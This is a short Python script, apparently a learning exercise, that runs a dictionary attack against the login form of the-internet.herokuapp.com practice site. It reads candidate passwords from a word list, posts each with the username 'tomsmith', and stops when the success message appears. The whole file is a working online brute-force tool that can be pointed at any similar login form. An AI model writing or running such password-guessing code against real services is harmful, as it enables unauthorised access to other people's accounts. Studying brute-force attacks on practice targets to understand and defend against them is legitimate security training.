import urllib.request
import urllib.parse

url = "https://the-internet.herokuapp.com/authenticate"

with open("dictionnaire.txt", "r", encoding="utf-8") as f:
    for ligne in f:
        mdp = ligne.strip()
        if not mdp:
            continue
        data = urllib.parse.urlencode({"username": "tomsmith", "password": mdp}).encode()
        html = urllib.request.urlopen(url, data=data).read().decode()
        if "You logged into a secure area!" in html:
            print("SUCCES -> Mot de passe trouve :", mdp)
            break
        else:
            print("Echec :", mdp)